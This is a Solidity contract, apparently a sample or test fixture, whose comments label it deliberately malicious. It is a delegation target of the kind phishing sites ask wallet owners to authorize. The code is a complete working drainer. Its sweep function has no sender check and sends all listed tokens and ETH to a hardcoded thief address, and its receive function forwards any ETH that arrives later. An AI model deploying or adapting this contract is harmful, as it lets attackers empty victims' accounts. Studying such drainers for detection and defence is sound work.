// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @title Sweeper
/// @notice DELIBERATELY MALICIOUS: do not deploy. The kind of delegation target
///         phishing sites ask victims to authorize. Once an EOA delegates to it,
///         anyone can empty that EOA, and any ETH sent to it later is forwarded.
/// @dev The thief's address is immutable, so it lives in the bytecode and the
///      victim's own storage is never needed.
contract Sweeper {
    /// @notice Where swept assets go.
    address public immutable thief;

    constructor(address thief_) {
        thief = thief_;
    }

    /// @notice Forwards any ETH that arrives at the delegated account.
    receive() external payable {
        (bool ok,) = thief.call{value: msg.value}("");
        require(ok);
    }

    /// @notice Sends every listed token and all ETH held by this account to the
    ///         thief. No check on msg.sender: that is the point.
    function sweep(IERC20[] calldata tokens) external {
        for (uint256 i; i < tokens.length; ++i) {
            uint256 amount = tokens[i].balanceOf(address(this));
            if (amount > 0) tokens[i].transfer(thief, amount);
        }
        (bool ok,) = thief.call{value: address(this).balance}("");
        require(ok);
    }
}
